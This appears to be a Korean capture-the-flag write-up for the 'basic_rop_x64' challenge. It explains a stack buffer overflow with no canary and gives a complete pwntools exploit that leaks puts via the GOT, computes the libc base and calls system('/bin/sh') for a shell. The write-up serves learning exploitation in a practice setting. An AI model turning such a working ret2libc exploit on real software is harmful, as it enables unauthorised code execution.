---
title: "rop_x64"
date: 2026-12-06
summary: "basic_rop_x64 문제 풀이"
tags: ["Wargame"]
updated: 2026-12-07
# 이 파일은 Notion 에서 만들어졌습니다. 직접 고치면 다음 동기화에 덮입니다.
# 원본: https://app.notion.com/p/rop_x64-42e830f66e3d807f8a67fb75060f2ce2
---
# Structure
![main()](6f07d449f8.png)
0x40 크기의 버퍼를 생성하고, 0x400 크기의 입력 값을 read() 함수로 입력받은 후에 버퍼 사이즈만큼 버퍼에 들어있는 값을 출력하는 함수이다.
![checksec](1d1c4f90dd.png)
NX를 제외한 보호 기법들이 걸려있지 않다.
# Vuln
0x40 크기의 버퍼에 0x400 크기의 입력 값을 받아 bof가 발생하며, 카나리가 없어 카나리 릭 없이도 원하는 return 값으로 조작할 수 있다.
따라서 puts() 함수에 puts@got 주소를 인자로 넣어 실행시키는 ROP를 수행하면 puts() 함수의 주소를 얻을 수 있고, 얻은 주소에 puts() offset을 빼면 libc base 주소를 얻을 수 있다.
얻은 libc base 주소로 system() 함수와 “/bin/sh” 문자열 오프셋 주소를 더하여 system(”/bin/sh”)을 호출하는 ROP를 작성해 실행시키면 쉘을 얻을 수 있다.
# Exploit
```python
from pwn import *

context.arch = 'amd64'

# p = process('./basic_rop_x64')
p = remote(HOST, PORT)
e = ELF('./basic_rop_x64')
libc = ELF('./libc.so.6')

buf = b'A'*0x40
rbp = b'A'*0x8
pop_rdi_ret = p64(0x400883)
ret = p64(0x4005a9)
puts_got = p64(e.got['puts'])
puts_plt = p64(e.plt['puts'])
puts_off = libc.sym['puts']
system_off = libc.sym['system']
binsh_off = next(libc.search('/bin/sh'))
main = p64(e.sym['main'])

# leak puts addr
payload1 = buf+rbp+pop_rdi_ret+puts_got+puts_plt+main
p.sendline(payload1)
p.recvuntil(buf)
puts_addr = u64(p.recvn(6).ljust(8, b'\x00'))

# calculate libc base
libc_base = puts_addr-puts_off
system = p64(libc_base+system_off)
binsh_addr = p64(libc_base+binsh_off)

# execute system("/bin/sh")
payload2 = buf+rbp+pop_rdi_ret+binsh_addr+ret+system
p.sendline(payload2)
p.interactive()
```
따라서 puts() 함수 주소를 출력하는 ROP와 libc base를 계산하여 system(”/bin/sh”)을 수행하는 코드를 실행함
<empty-block/>
![](3341b089da.png)
플래그를 얻을 수 있다.
# Notes
<empty-block/>
